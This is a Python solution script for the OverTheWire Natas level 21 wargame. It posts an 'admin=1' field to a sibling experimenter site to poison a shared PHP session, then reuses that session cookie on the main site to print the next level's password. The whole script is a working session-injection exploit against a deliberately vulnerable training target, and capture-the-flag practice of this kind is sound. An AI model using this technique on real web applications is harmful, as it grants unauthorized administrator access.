import requests
import re

URL1 = "http://natas21.natas.labs.overthewire.org?debug"
URL2 = "http://natas21-experimenter.natas.labs.overthewire.org?debug"
AUTH = ("natas21", "<password>")

def inject_admin_flag():
    data={"submit":"1", "admin":"1"}
    response = requests.post(url=URL2, auth=AUTH, data=data)
    match = re.search(r'PHPSESSID=(\w+)', str(response.cookies))
    return match.group(1)

def read_password(session_id: str):
    response = requests.get(url=URL1, auth=AUTH, cookies={"PHPSESSID": session_id})
    print(response.text)

session_id = inject_admin_flag()
read_password(session_id)
